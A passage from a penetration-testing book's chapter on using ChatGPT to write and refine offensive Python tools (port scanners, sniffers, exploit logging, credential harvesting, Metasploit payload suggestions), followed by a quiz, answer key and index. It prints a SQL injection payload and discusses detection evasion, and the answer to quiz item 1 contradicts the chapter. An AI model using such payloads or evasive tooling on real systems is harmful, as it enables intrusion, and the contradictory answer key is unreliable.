In the realm of offensive cyber security, code generation with ChatGPT can be instrumental in creating scripts or tools for penetration testing and vulnerability assessment. Here, ChatGPT can help automate routine tasks, generate custom payloads, or even simulate attack patterns for testing purposes. We can find custom instructions here:

[https://help.openai.com/en/articles/8096356-custom-instructions-for-chatgpt](https://help.openai.com/en/articles/8096356-custom-instructions-for-chatgpt)

*   Example 1: Generating a basic SQL injection payload. Prompt to ChatGPT: Generate a simple SQL injection payload to test for vulnerabilities. ChatGPT’s response might be something like: (' OR '1'='1). This is a basic example of an SQL injection payload that can be used in a controlled environment to test for SQL injection vulnerabilities.
*   Example 2: Script for basic network scanning. Prompt: Create a Python script for scanning open ports on a target IP. ChatGPT’s output might resemble the following figure:

![](images/Figure_14.1.png)

Figure 14.1: Port Scanner generated by ChatGPT

We see in [Figure 14.1](#ch14.xhtml_fig14-1), this script can be used to identify open ports on a target IP within a specified range. For offensive cybersecurity, code completion with ChatGPT can involve refining scripts for network penetration, automating exploitation tasks, or optimizing attack vectors.

Example 1: Completing a basic packet sniffer script. The original incomplete script is as follows:

import socket

def packet_sniffer():

# Create a raw socket to sniff packets

![](images/Figure_14.2.png)

Figure 14.2: Code completion with ChatGPT

In [Figure 14.2](#ch14.xhtml_fig14-2), we just write two lines which is the importing socket module and the function for creating a sniffer and ChatGPT complete the code for us. This script, when run, will sniff and print out packets that the machine receives.

Example 2: Enhancing an exploit script:

During our engagement in penetration testing to red teaming, we may use online exploits, and during the execution of our exploit, we may encounter many errors. We can use ChatGPT to add logging to our exploit to know what type of error we face during the execution. For example:

Original script: # Exploit script for a known vulnerability

Prompt to ChatGPT: Enhance this exploit script to include logging of successful exploits.

![](images/Figure_14.3.png)

Figure 14.3: ChatGPT adding logging to know exploits

This script in [Figure 14.3](#ch14.xhtml_fig14-3) would attempt an exploit and log the outcome, providing a record of successful and failed attempts.

Utilizing ChatGPT for generating and completing code in offensive cyber security contexts can expedite the development of security tools, testing scripts, and exploit code. However, it is crucial to emphasize that these tools and techniques should only be used in ethical, legal, and controlled environments, such as penetration testing authorized by the owner of the target systems or networks.

[Enhancing code quality and efficiency](#contents.xhtml_sc2_350a)

In the realm of offensive cybersecurity, the efficiency and discretion of your tools are paramount. From ensuring your code flies under the radar to optimizing its execution for rapid deployment, every line matters. Here are the ways in which ChatGPT can elevate your cybersecurity toolkit:

*   Minimizing code footprint: Code optimization is crucial in offensive cybersecurity, where efficiency, stealth, and effectiveness are key. ChatGPT can assist in optimizing code for better performance and reduced footprint, essential for avoiding detection and enhancing payload delivery.

Example: Consider a Python script for a basic network reconnaissance tool. The original code might use multiple loops and conditional statements. ChatGPT can suggest a more compact version using list comprehensions or built-in functions, which reduces the overall size of the script, making it less detectable.

*   Improving algorithm efficiency: Example: For a password-cracking script, efficiency is vital. If the initial script uses a basic brute-force approach, ChatGPT can suggest implementing more efficient algorithms like dictionary attacks or employing heuristics based on common password patterns.
*   Debugging and refactoring assistance: Debugging is a critical aspect of ensuring that offensive tools work as intended without causing unintended harm. Refactoring, on the other hand, involves restructuring existing code to improve its readability and efficiency without changing its behavior.
*   Identifying and resolving bugs: Example: In a script designed for SQL injection testing, ChatGPT can help identify logical errors, such as incorrectly formed SQL queries or mishandling of response data. By analyzing the code, ChatGPT can pinpoint specific lines or sections where the logic does not align with the intended outcome.
*   Code refactoring for improved readability and maintenance: A complex script used for network penetration might have grown unwieldy over time. ChatGPT can assist in breaking down the script into functions or modules, suggesting better variable naming, and introducing comments for documentation, making the code easier to understand and maintain.
*   Optimizing a network scanner script: Original code: A verbose script with repetitive code blocks for scanning different ports. ChatGPT Suggestion: Consolidate repetitive blocks into a single function with parameters for port ranges, reducing the code size and improving readability.
*   Debugging a payload delivery script: Issue: A script designed to deliver a payload fails intermittently. ChatGPT Assistance: Analyze the script to identify non-obvious logical errors, such as incorrect handling of network responses or timing issues, and suggest corrections.
*   Refactoring an exploit script: The original code is a monolithic script with mixed functionalities. ChatGPT Suggestion: Break down the script into discrete functions, each handling a specific part of the exploit. Suggest using more descriptive variable names and adding comments to explain the purpose of each function. Let us take a practical example of optimizing a port scanner.

![](images/Figure_14.4.png)

Figure 14.4: Difference between our code and ChatGPT enhancements

We see in [Figure 14.4](#ch14.xhtml_fig14-4) the optimized version uses a context manager for the socket, ensuring that it is properly closed after the check, thus improving resource management.

Let us look at another example of refactoring a credential harvesting script:

![](images/Figure_14.5.png)

Figure 14.5: Difference between our code and ChatGPT refactoring

We see in [Figure 14.5](#ch14.xhtml_fig14-5) that ChatGPT suggests breaking down the complex harvest function into smaller, more manageable functions. This not only improves readability but also makes the code easier to maintain and debug.

Through these examples, we see how ChatGPT can assist in optimizing and refactoring code in offensive cyber security contexts. It is important to use these suggestions as a starting point and thoroughly test and validate any changes made to the code. Remember, the use of such tools and techniques should always be within the bounds of ethical hacking and legal frameworks.

[Leveraging ChatGPT in Machine Learning projects](#contents.xhtml_sc2_351a)

Leveraging ChatGPT in Machine Learning (ML) projects can significantly enhance the efficiency, creativity, and effectiveness of your work. This powerful tool can assist in various aspects of ML projects, from the initial conceptual stages through to debugging and optimization. This section discusses how ChatGPT can be a game-changer in your ML endeavors.

[Data preprocessing and analysis](#contents.xhtml_sc3_352a)

Data preprocessing and analysis are critical steps in cyber security machine learning projects. They involve cleaning, organizing, and extracting meaningful features from raw data, which might include logs, network traffic, or user behavior data.

[Example: Preprocessing network traffic data for anomaly detection](#contents.xhtml_sc4_353a)

Scenario: You are working on an ML model to detect anomalies in network traffic. The data preprocessing steps are as follows:

1.  Convert raw traffic logs into a structured format (for example, CSV).
2.  Normalize features like packet size or request frequency.
3.  Encode categorical data, like protocol types, into numerical values.
4.  ChatGPT Suggestion: Code Snippet for Normalizing Data in Python

![](images/Image225538.png)

Figure 14.6: ChatGPT code for detecting network packet size

We see in [Figure 14.6](#ch14.xhtml_fig14-6) that the code snippet demonstrates how to normalize numerical features in network traffic data, making them suitable for ML models.

[Model development and fine-tuning](#contents.xhtml_sc3_354a)

Developing and fine-tuning ML models in cyber security involves selecting the right model, training it on your data, and then fine-tuning the parameters for optimal performance.

[Example: Training a model for malware detection](#contents.xhtml_sc4_355a)

Scenario: You aim to train a model to classify files as malicious or benign. The model development steps are as follows:

1.  Choose a suitable model (for example, Random Forest, Neural Networks).
2.  Split your preprocessed data into training and testing sets.
3.  Train the model on the training set.
4.  ChatGPT Suggestion: Code Snippet for Training a Random Forest Model

![](images/Figure_14.7.png)

Figure 14.7: Random Forest classifier, training it on a dataset for malware detection

We see in [Figure 14.7](#ch14.xhtml_fig14-7) that the code demonstrates initializing a Random Forest classifier, training it on a dataset for malware detection, and then evaluating its accuracy.

Leveraging ChatGPT in ML projects for cyber security can streamline the data preprocessing and model development phases, making it easier to deploy effective solutions. These examples illustrate how ChatGPT can assist in automating routine coding tasks, allowing cybersecurity professionals to focus on more complex aspects of their projects.

[Integrating ChatGPT with Python libraries and frameworks](#contents.xhtml_sc2_356a)

Integrating ChatGPT with Python libraries and frameworks can enhance offensive cyber security tools and scripts by automating tasks, generating code, or even interacting with other tools within the Python ecosystem.

[Example: Integration with Scapy for network packet crafting](#contents.xhtml_sc3_357a)

Scenario: Using ChatGPT to generate custom Scapy scripts for sophisticated packet crafting and manipulation. Follow the given integration steps:

1.  Import Scapy and other necessary libraries.
2.  Use ChatGPT to generate a Scapy script based on specific requirements (for example, crafting a packet with certain flags set for network probing).
3.  ChatGPT Suggestion: Code Snippet for Scapy Integration

![](images/Figure_14.8.png)

Figure 14.8: Crafts a TCP packet with custom flags using Scapy

In [Figure 14.8](#ch14.xhtml_fig14-8), it shows how to create a function that crafts a TCP packet with custom flags using Scapy, which could be used for network testing in a controlled environment.

[Custom integrations and extensions](#contents.xhtml_sc3_358a)

Custom integrations involve combining ChatGPT’s capabilities with specialized Python libraries or proprietary codebases to create tailored solutions for offensive cybersecurity tasks.

[Example: Extending exploit development tools with ChatGPT](#contents.xhtml_sc4_359a)

Scenario: Building an extension for an exploit development framework (like Metasploit) that uses ChatGPT to suggest payload optimizations or evasion techniques. Follow these integration steps:

1.  Interface with the framework’s API or scripting environment.
2.  Use ChatGPT to generate or refine payloads based on the current target environment.
3.  ChatGPT Suggestion: Code Snippet for Metasploit Integration

![](images/Figure_14.9.png)

Figure 14.9: Script interacts with Metasploit via pymetasploit3

In the example in [Figure 14.9](#ch14.xhtml_fig14-9), the script interacts with Metasploit via pymetasploit3 and uses ChatGPT to suggest a payload based on the target OS and exploit type.

The integration of ChatGPT with Python libraries and frameworks in the field of offensive cybersecurity offers a path to more sophisticated, efficient, and automated tools. Through examples like Scapy integration for packet crafting or extending Metasploit with AI-generated payloads, we see the potential for advanced cyber operations. However, it is important to remember that such tools should be used responsibly and ethically, adhering to legal guidelines and only in authorized testing environments.

[Challenges and best practices in ChatGPT-Python integration](#contents.xhtml_sc2_360a)

Integrating ChatGPT with Python for offensive cybersecurity tasks comes with unique challenges. Understanding these pitfalls and how to mitigate them is crucial for successful implementation. Let us take a look at them:

*   Overreliance on AI-generated code:
    *   Pitfall: Relying too heavily on AI for code generation can lead to suboptimal or insecure code, as AI models might not always understand the nuances of cyber security tasks.
    *   Mitigation: Always review and manually test AI-generated code. Ensure it adheres to security best practices. Use ChatGPT as a tool to assist, not replace, your expertise.
    *   Complex codes: ChatGPT does provide a right code in the first output when it comes to complex projects, and it has some code errors. Also. providing more details of what you want will avoid multiple errors in the beginning. Usually, the best practice is to write your own code and then use ChatGPT to enhance and optimize your code.
    *   Example: When generating a network scanning script, do not just accept the first output from ChatGPT. Test its functionality and efficiency in a controlled environment, and refine it based on your observations.
*   Misinterpreting AI suggestions:
    *   Pitfall: Misinterpreting ChatGPT’s suggestions could lead to ineffective or harmful actions, especially in sensitive cybersecurity tasks.
    *   Mitigation: Always contextualize ChatGPT’s suggestions within your knowledge and the specific scenario. Cross-reference with trusted sources if unsure.
    *   Example: If ChatGPT suggests a potential vulnerability in a system, verify it through manual testing or using trusted security tools before proceeding.
*   Maintaining privacy and confidentiality:
    *   Best practice: Be mindful of data privacy and confidentiality when using ChatGPT for analyzing or generating scripts that handle sensitive information.
    *   Example: When analyzing a phishing email, ensure that no sensitive personal information is exposed or stored unnecessarily.

The integration of ChatGPT with Python in offensive cyber security requires a balanced approach that considers both the technical challenges and ethical implications. While AI can significantly enhance efficiency and capability, it should be used judiciously, with a strong emphasis on manual oversight, ethical hacking principles, and legal compliance. The examples provided illustrate how to responsibly leverage AI in this field while maintaining high standards of security and ethics.

[Conclusion](#contents.xhtml_sc2_361a)

In the first part of this chapter, we began with understanding ChatGPT’s effectiveness in generating and completing codes like creating Python network port scanner and completing a basic packet sniffer script. We learned how to use ChatGPT for minimizing code footprint and code refactoring, for improved readability and maintenance. We also learned leveraging ChatGPT in ML projects such as data preprocessing and analysis. We used examples like preprocessing network traffic data for anomaly detection and model development and fine-tuning. We now know how to use ChatGPT integration with Python libraries and frameworks like integration with Scapy for network packet crafting. Finally, we have understood the challenges and best practices in ChatGPT-Python integration.

[General questions](#contents.xhtml_sc2_362a)

1.  Scapy can be integrated with ChatGPT for network packet crafting. True/false
2.  Relying too heavily on AI for code generation can lead to suboptimal or insecure code. True/false
3.  ChatGPT does not provide the right code in the first output when it comes to complex projects. True/false
4.  Data privacy is not considered an issue with ChatGPT. True/false

[Answers](#contents.xhtml_sc3_362aa)

General Questions:

1.  False
2.  True
3.  True
4.  False

[Programming challenge](#contents.xhtml_sc2_363a)

Use ChatGPT to generate a Python code that can test SQL injection in GET request-testing web applications.

Join our book’s Discord space

Join the book’s Discord Workspace for Latest updates, Offers, Tech happenings around the world, New Release and Sessions with the Authors:

**[https://discord.bpbonline.com](https://discord.bpbonline.com)**

![](images/fm1.png)

# Index

Symbols

4-way handshake

about [107](#ch04.xhtml_page107)

concept term, utilizing [108](#ch04.xhtml_page108)

frame, utilizing [108](#ch04.xhtml_page108), [109](#ch04.xhtml_page109)

A

Android Debug Bridge (ADB) [17](#ch01.xhtml_page17)

apachefriends

reference link [211](#ch08.xhtml_page211)

ARP ping [144](#ch05.xhtml_page144), [145](#ch05.xhtml_page145)

B

Basic Service Set Identifier (BSSID) [187](#ch07.xhtml_page187)-[189](#ch07.xhtml_page189)

Big and little endian [280](#ch10.xhtml_page280), [281](#ch10.xhtml_page281)

brute force [72](#ch03.xhtml_page72)

Buffer overflow

about [285](#ch10.xhtml_page285)-[288](#ch10.xhtml_page288)

EIP, offset [290](#ch10.xhtml_page290)-[293](#ch10.xhtml_page293)

exploit, writing [288](#ch10.xhtml_page288)-[290](#ch10.xhtml_page290)

shellcode, free-space [293](#ch10.xhtml_page293)

Burp Suite

about [334](#ch12.xhtml_page334)

extensions, plugging [336](#ch12.xhtml_page336), [337](#ch12.xhtml_page337)

features [334](#ch12.xhtml_page334)-[336](#ch12.xhtml_page336)

Burp Suite Professional

about [363](#ch12.xhtml_page363)

concepts [364](#ch12.xhtml_page364)

installing [364](#ch12.xhtml_page364), [365](#ch12.xhtml_page365)

Business logic, vulnerabilities [257](#ch09.xhtml_page257)-[259](#ch09.xhtml_page259)

C

ChatGPT

challenges [410](#ch14.xhtml_page410), [411](#ch14.xhtml_page411)

code, generating [402](#ch14.xhtml_page402)-[404](#ch14.xhtml_page404)

data, preprocessing [406](#ch14.xhtml_page406)

extensions, integrating [409](#ch14.xhtml_page409), [410](#ch14.xhtml_page410)

fine-tuning [407](#ch14.xhtml_page407), [408](#ch14.xhtml_page408)

libraries, integrating [408](#ch14.xhtml_page408), [409](#ch14.xhtml_page409)

machine learning, utilizing [406](#ch14.xhtml_page406)

quality, enhancing [404](#ch14.xhtml_page404)-[406](#ch14.xhtml_page406)

cookies, extracting [218](#ch08.xhtml_page218)-[220](#ch08.xhtml_page220)

CPU registers [265](#ch10.xhtml_page265)

credential attacks [52](#ch02.xhtml_page52)

credential attacks, types

offline credentials [53](#ch02.xhtml_page53), [54](#ch02.xhtml_page54)

online credentials [52](#ch02.xhtml_page52), [53](#ch02.xhtml_page53)

Cross-site scripting, consequence

data, theft [359](#ch12.xhtml_page359)

malware, distributing [359](#ch12.xhtml_page359)

phishing [359](#ch12.xhtml_page359)

session, hijacking [359](#ch12.xhtml_page359)

Cross-site scripting, types

DOM XSS [243](#ch09.xhtml_page243)

reflected XSS [242](#ch09.xhtml_page242)

store, persistent XSS [242](#ch09.xhtml_page242), [243](#ch09.xhtml_page243)

Cross-site scripting (XSS)

about [241](#ch09.xhtml_page241)

HTTP, vulnerabilities [243](#ch09.xhtml_page243)

penetration, testing [244](#ch09.xhtml_page244)-[252](#ch09.xhtml_page252)

Cross-site trace (XST) [238](#ch09.xhtml_page238), [239](#ch09.xhtml_page239)

crypto world, types

encoding [48](#ch02.xhtml_page48), [49](#ch02.xhtml_page49)

Encryption [49](#ch02.xhtml_page49)

Hashing [50](#ch02.xhtml_page50), [51](#ch02.xhtml_page51)

Obfuscation [51](#ch02.xhtml_page51), [52](#ch02.xhtml_page52)

D

Data visualization [322](#ch11.xhtml_page322)-[325](#ch11.xhtml_page325)

deauthentication

about [205](#ch07.xhtml_page205)

concepts [206](#ch07.xhtml_page206)

Python, using [205](#ch07.xhtml_page205)

Debugger, tools

GDB [283](#ch10.xhtml_page283)

Immunity [283](#ch10.xhtml_page283)

OllyDbg [283](#ch10.xhtml_page283)

PEDA [284](#ch10.xhtml_page284)

x32dbg/x64dbg [283](#ch10.xhtml_page283)

DNS

about [118](#ch04.xhtml_page118)

common, uses [118](#ch04.xhtml_page118), [119](#ch04.xhtml_page119)

concepts [119](#ch04.xhtml_page119)-[121](#ch04.xhtml_page121)

DNS, queries

iterative [118](#ch04.xhtml_page118)

non-recursive [118](#ch04.xhtml_page118)

recursive [118](#ch04.xhtml_page118)

document, image extracting [220](#ch08.xhtml_page220)-[222](#ch08.xhtml_page222)

E

EFLAGS registers [268](#ch10.xhtml_page268)

EFLAGS registers, flag

Auxiliary carry Flag (AF) [269](#ch10.xhtml_page269)

Carry Flag (CF) [269](#ch10.xhtml_page269)

Direction Flag (OF) [268](#ch10.xhtml_page268)

Interrupt Flag (IF) [268](#ch10.xhtml_page268)

Overflow Flag (OF) [268](#ch10.xhtml_page268)

Parity Flag (PF) [269](#ch10.xhtml_page269)

Sign Flag (SF) [268](#ch10.xhtml_page268)

Trap Flag (TF) [268](#ch10.xhtml_page268)

Zero Flag (ZF) [268](#ch10.xhtml_page268)

Encryption Algorithms, types

Asymmetric [50](#ch02.xhtml_page50)

Symmetric [49](#ch02.xhtml_page49), [50](#ch02.xhtml_page50)

ethernet network [100](#ch04.xhtml_page100)

Exploitation, tools

Burp Suite [22](#ch01.xhtml_page22)

cracking, tools [23](#ch01.xhtml_page23)

Hydra [23](#ch01.xhtml_page23)

Metasploit Framework [19](#ch01.xhtml_page19)

social engineering toolkit [22](#ch01.xhtml_page22)

SQLMAP [22](#ch01.xhtml_page22)

Veil [20](#ch01.xhtml_page20)-[22](#ch01.xhtml_page22)

exploit, building [295](#ch10.xhtml_page295)-[297](#ch10.xhtml_page297)

Exploit Development, protecting [297](#ch10.xhtml_page297)

F

file analysis [302](#ch11.xhtml_page302), [303](#ch11.xhtml_page303)

file analysis, types

Behavioral [303](#ch11.xhtml_page303)

code [304](#ch11.xhtml_page304)

Dynamic [303](#ch11.xhtml_page303)

Heuristic [304](#ch11.xhtml_page304)

signature-based [304](#ch11.xhtml_page304)

Static [303](#ch11.xhtml_page303)

file metadata

about [304](#ch11.xhtml_page304)

executables, analyzing [305](#ch11.xhtml_page305), [306](#ch11.xhtml_page306)

File Transfer Protocol (FTP) [76](#ch03.xhtml_page76)-[80](#ch03.xhtml_page80)

fuzz() function [142](#ch05.xhtml_page142)

Fuzzing

about [285](#ch10.xhtml_page285)

challenges [399](#ch13.xhtml_page399)

concepts, utilizing [380](#ch13.xhtml_page380)

Linux, environments [391](#ch13.xhtml_page391)-[395](#ch13.xhtml_page395)

network protocols, optimizing [381](#ch13.xhtml_page381)-[386](#ch13.xhtml_page386)

Python, fundamentals [371](#ch13.xhtml_page371), [372](#ch13.xhtml_page372)

source, developing [386](#ch13.xhtml_page386)

target, applications [376](#ch13.xhtml_page376)-[379](#ch13.xhtml_page379)

tools, utilizing [374](#ch13.xhtml_page374), [375](#ch13.xhtml_page375)

types [373](#ch13.xhtml_page373), [374](#ch13.xhtml_page374)

web application, utilizing [396](#ch13.xhtml_page396)-[398](#ch13.xhtml_page398)

window, executing [387](#ch13.xhtml_page387)-[390](#ch13.xhtml_page390)

Fuzzing, concepts

industry, compliance [371](#ch13.xhtml_page371)

robustness, improving [371](#ch13.xhtml_page371)

scalable, testing [371](#ch13.xhtml_page371)

threat landscapes, adapting [371](#ch13.xhtml_page371)

vulnerabilities, uncovering [370](#ch13.xhtml_page370), [371](#ch13.xhtml_page371)

zero-day exploits, preventing [371](#ch13.xhtml_page371)

Fuzzing, tools

American Fuzzy Lop (AFL) [387](#ch13.xhtml_page387)

Peach Fuzzer [387](#ch13.xhtml_page387)

Sulley [387](#ch13.xhtml_page387)

G

general-purpose register [265](#ch10.xhtml_page265)

general-purpose register, capacity

EAX [266](#ch10.xhtml_page266)

EBX [266](#ch10.xhtml_page266)

ECX [266](#ch10.xhtml_page266)

EDX [266](#ch10.xhtml_page266)

H

hidden web, directory [225](#ch08.xhtml_page225)-[227](#ch08.xhtml_page227)

HTTP methods [210](#ch08.xhtml_page210)-[215](#ch08.xhtml_page215)

I

image, metadata [222](#ch08.xhtml_page222)-[224](#ch08.xhtml_page224)

Immunity Debugger [284](#ch10.xhtml_page284)

Immunity Debugger, components

CPU instructions [285](#ch10.xhtml_page285)

Dump [285](#ch10.xhtml_page285)

register [285](#ch10.xhtml_page285)

Stack [285](#ch10.xhtml_page285)

Intel CPU, architecture [265](#ch10.xhtml_page265)

IP packet

architectures [102](#ch04.xhtml_page102)

key, components [102](#ch04.xhtml_page102), [103](#ch04.xhtml_page103)

J

Jython

about [337](#ch12.xhtml_page337), [338](#ch12.xhtml_page338)

credentials, utilizing [348](#ch12.xhtml_page348)-[354](#ch12.xhtml_page354)

cross-origin resources, sharing [339](#ch12.xhtml_page339)-[343](#ch12.xhtml_page343)

installing [338](#ch12.xhtml_page338)

misconfiguration, detecting [338](#ch12.xhtml_page338), [339](#ch12.xhtml_page339)

sensitive data, exploring [343](#ch12.xhtml_page343)-[348](#ch12.xhtml_page348)

vulnerabilities, detecting [354](#ch12.xhtml_page354)

M

Malicious PDF Files, analyzing [307](#ch11.xhtml_page307)

Malicious PDF Files, aspects

links [316](#ch11.xhtml_page316), [317](#ch11.xhtml_page317)

outlines [316](#ch11.xhtml_page316)

page, number [316](#ch11.xhtml_page316)

PDF metadata [316](#ch11.xhtml_page316)

text, content [316](#ch11.xhtml_page316)

Malicious PDF Files, components

actions [309](#ch11.xhtml_page309)

body [308](#ch11.xhtml_page308)

cross-reference [308](#ch11.xhtml_page308)

EOF marker [309](#ch11.xhtml_page309)

file, embedding [309](#ch11.xhtml_page309)

header [308](#ch11.xhtml_page308)

JavaScript [309](#ch11.xhtml_page309)

obfuscation, techniques [309](#ch11.xhtml_page309)

rich media, content [309](#ch11.xhtml_page309)

trailer [308](#ch11.xhtml_page308)

XFA, forms [309](#ch11.xhtml_page309)

Malicious PDF Files, modules

hashlib [312](#ch11.xhtml_page312)

magic [312](#ch11.xhtml_page312)

PyPDF2 [312](#ch11.xhtml_page312)

Malicious PDF Files, risks

obfuscation [307](#ch11.xhtml_page307)

phishing [307](#ch11.xhtml_page307)

scripts, objects embedding [307](#ch11.xhtml_page307)

social, engineering [307](#ch11.xhtml_page307)

vulnerabilities, exploiting [307](#ch11.xhtml_page307)

Metasploit Framework, modules

auxiliary [19](#ch01.xhtml_page19)

Encoder [20](#ch01.xhtml_page20)

exploit [20](#ch01.xhtml_page20)

NOP [20](#ch01.xhtml_page20)

payload [20](#ch01.xhtml_page20)

post [20](#ch01.xhtml_page20)

N

network forensics [325](#ch11.xhtml_page325)-[330](#ch11.xhtml_page330)

network forensics, reasons

automation [325](#ch11.xhtml_page325)

packet, manipulating [325](#ch11.xhtml_page325)

network monitoring

about [162](#ch06.xhtml_page162), [163](#ch06.xhtml_page163)

DNS, monitoring [178](#ch06.xhtml_page178), [179](#ch06.xhtml_page179)

HTTP, monitoring [176](#ch06.xhtml_page176)-[178](#ch06.xhtml_page178)

protocols [165](#ch06.xhtml_page165), [166](#ch06.xhtml_page166)

Scapy, analyzing [173](#ch06.xhtml_page173)-[176](#ch06.xhtml_page176)

Scapy traffic, analyzing [180](#ch06.xhtml_page180)-[182](#ch06.xhtml_page182)

SNMP, components [165](#ch06.xhtml_page165)

string, community [164](#ch06.xhtml_page164)

network monitoring, keys

device, availability [163](#ch06.xhtml_page163)

protocols, data monitoring [163](#ch06.xhtml_page163)

security, monitoring [164](#ch06.xhtml_page164)

storage, monitoring [164](#ch06.xhtml_page164)

traffic, monitoring [163](#ch06.xhtml_page163)

network monitoring, tools

SNMP [164](#ch06.xhtml_page164)

SNMP agent [164](#ch06.xhtml_page164)

SNMP manager [164](#ch06.xhtml_page164)

SNMP strings [164](#ch06.xhtml_page164)

NMAP, methods

ACK, scanning [128](#ch05.xhtml_page128)

SYN, scanning [128](#ch05.xhtml_page128)

UDP, scanning [128](#ch05.xhtml_page128), [129](#ch05.xhtml_page129)

NMAP (Network Mapper) [17](#ch01.xhtml_page17)

NMAP with firewalls, bypassing [18](#ch01.xhtml_page18)

O

open redirect [354](#ch12.xhtml_page354)-[358](#ch12.xhtml_page358)

open redirect, concepts

malware, distributing [354](#ch12.xhtml_page354)

phishing, attacks [354](#ch12.xhtml_page354)

URL-Block tools, bypassing [354](#ch12.xhtml_page354)

website, harming [354](#ch12.xhtml_page354)

Open redirect with Python, optimizing [252](#ch09.xhtml_page252)-[254](#ch09.xhtml_page254)

OWASP Zed Attack Proxy (ZAP)

about [365](#ch12.xhtml_page365)

key, features [365](#ch12.xhtml_page365)

use, cases [366](#ch12.xhtml_page366)

P

packet [150](#ch05.xhtml_page150)

packet, concepts

ARP header [151](#ch05.xhtml_page151)-[154](#ch05.xhtml_page154)

ARP, poisoning [156](#ch05.xhtml_page156), [157](#ch05.xhtml_page157)

data, hiding [155](#ch05.xhtml_page155)

ICMP header [150](#ch05.xhtml_page150), [151](#ch05.xhtml_page151)

Packet sniffing [167](#ch06.xhtml_page167)-[173](#ch06.xhtml_page173)

PDFID, script

/AA [310](#ch11.xhtml_page310)

AcroForm [310](#ch11.xhtml_page310)

EmbeddedFile [310](#ch11.xhtml_page310)

endobj [310](#ch11.xhtml_page310)

endstream [310](#ch11.xhtml_page310)

JBIG2Decode [310](#ch11.xhtml_page310)

openaction [310](#ch11.xhtml_page310)

XML Architecture [310](#ch11.xhtml_page310)

Penetration Testing

about [2](#ch01.xhtml_page2), [3](#ch01.xhtml_page3)

blue team, assessments [7](#ch01.xhtml_page7)

exploits, writing [3](#ch01.xhtml_page3), [4](#ch01.xhtml_page4)

purple team, assessments [8](#ch01.xhtml_page8)

red team, assessments [5](#ch01.xhtml_page5)

reverse, engineering [10](#ch01.xhtml_page10)

social engineering [5](#ch01.xhtml_page5)

term, hacking [4](#ch01.xhtml_page4)

Vulnerability Assessments (VA) [4](#ch01.xhtml_page4), [5](#ch01.xhtml_page5)

Penetration Testing, categories

automated [3](#ch01.xhtml_page3)

manual [3](#ch01.xhtml_page3)

Penetration Testing, phases

exploitation [11](#ch01.xhtml_page11)

intelligence, gathering [10](#ch01.xhtml_page10)

post-exploitation [11](#ch01.xhtml_page11)

reporting [11](#ch01.xhtml_page11), [12](#ch01.xhtml_page12)

vulnerability, analyzing [11](#ch01.xhtml_page11)

Penetration Testing, techniques

black box [9](#ch01.xhtml_page9)

combine box [9](#ch01.xhtml_page9)

gray box [9](#ch01.xhtml_page9)

white box [9](#ch01.xhtml_page9)

Penetration Testing, tools

John the Ripper [23](#ch01.xhtml_page23)

Maltego [18](#ch01.xhtml_page18)

Mimikatz [24](#ch01.xhtml_page24)

Netcat [18](#ch01.xhtml_page18)

NMAP (Network Mapper) [17](#ch01.xhtml_page17)

recon, service identifying [17](#ch01.xhtml_page17)

Responder [24](#ch01.xhtml_page24)

theHarvester [18](#ch01.xhtml_page18)

Penetration Testing, types

Android, utilizing [15](#ch01.xhtml_page15)

client-side [15](#ch01.xhtml_page15), [16](#ch01.xhtml_page16)

iOS, vulnerabilites [14](#ch01.xhtml_page14)

mobile, applications [13](#ch01.xhtml_page13)

server-side [16](#ch01.xhtml_page16)

VAPT Tools, utilizing [16](#ch01.xhtml_page16), [17](#ch01.xhtml_page17)

WEP, encrypting [13](#ch01.xhtml_page13)

wireless, testing [12](#ch01.xhtml_page12)

WPA2, encrypting [13](#ch01.xhtml_page13)

WPA3, encrypting [13](#ch01.xhtml_page13)

phishing, forms

credentials [6](#ch01.xhtml_page6)

exploit [6](#ch01.xhtml_page6)

request [6](#ch01.xhtml_page6)

Physical Assessments, types

active physical [7](#ch01.xhtml_page7)

passive physical [7](#ch01.xhtml_page7)

port scanner [113](#ch04.xhtml_page113), [114](#ch04.xhtml_page114)

pycommand [290](#ch10.xhtml_page290)

Python 3

2.X and 3.X, comparing [26](#ch01.xhtml_page26)

about [24](#ch01.xhtml_page24)

comments, analyzing [42](#ch01.xhtml_page42)

environment, securing [25](#ch01.xhtml_page25)

environment, setting up [27](#ch01.xhtml_page27)

functions, utilizing [42](#ch01.xhtml_page42)

libraries, hacking [29](#ch01.xhtml_page29), [30](#ch01.xhtml_page30)

modules, importing [28](#ch01.xhtml_page28), [29](#ch01.xhtml_page29)

scripting language, comparing [25](#ch01.xhtml_page25)

script, using [28](#ch01.xhtml_page28)

third-party libraries, setting up [27](#ch01.xhtml_page27)

threading [44](#ch01.xhtml_page44)

Python 3, operators

arithmetic operators [41](#ch01.xhtml_page41)

assignment operators [40](#ch01.xhtml_page40)

comparison operators [40](#ch01.xhtml_page40)

logical, membership [41](#ch01.xhtml_page41)

Python 3 passwords, attacking

Crack MD5 [59](#ch02.xhtml_page59)-[63](#ch02.xhtml_page63)

Crack Protected, files [65](#ch02.xhtml_page65)-[67](#ch02.xhtml_page67)

Crack SHA1 [63](#ch02.xhtml_page63)-[65](#ch02.xhtml_page65)

usernames, generating [54](#ch02.xhtml_page54)-[58](#ch02.xhtml_page58)

Python 3, statements

conditional, handling [39](#ch01.xhtml_page39)

elif [37](#ch01.xhtml_page37), [38](#ch01.xhtml_page38)

for, loops [38](#ch01.xhtml_page38)

if/else [36](#ch01.xhtml_page36), [37](#ch01.xhtml_page37)

while, loops [38](#ch01.xhtml_page38), [39](#ch01.xhtml_page39)

Python 3, variables

Dictionaries, accessing [35](#ch01.xhtml_page35), [36](#ch01.xhtml_page36)

indentation [30](#ch01.xhtml_page30)

integer, conversioning [34](#ch01.xhtml_page34)

lengths, slicing [33](#ch01.xhtml_page33)

lists, analyzing [34](#ch01.xhtml_page34), [35](#ch01.xhtml_page35)

numeric value, utilizing [30](#ch01.xhtml_page30), [31](#ch01.xhtml_page31)

string format, operator [32](#ch01.xhtml_page32), [33](#ch01.xhtml_page33)

strings [31](#ch01.xhtml_page31), [32](#ch01.xhtml_page32)

tuples, utilizing [35](#ch01.xhtml_page35)

Python live host [114](#ch04.xhtml_page114)-[117](#ch04.xhtml_page117)

Python modules [215](#ch08.xhtml_page215)

Python Nmap [129](#ch05.xhtml_page129)-[134](#ch05.xhtml_page134)

R

rdpcap [182](#ch06.xhtml_page182)

S

Scapy [134](#ch05.xhtml_page134)-[137](#ch05.xhtml_page137)

Scapy port, scanning [149](#ch05.xhtml_page149), [150](#ch05.xhtml_page150)

Scapy, traceroute [146](#ch05.xhtml_page146)-[148](#ch05.xhtml_page148)

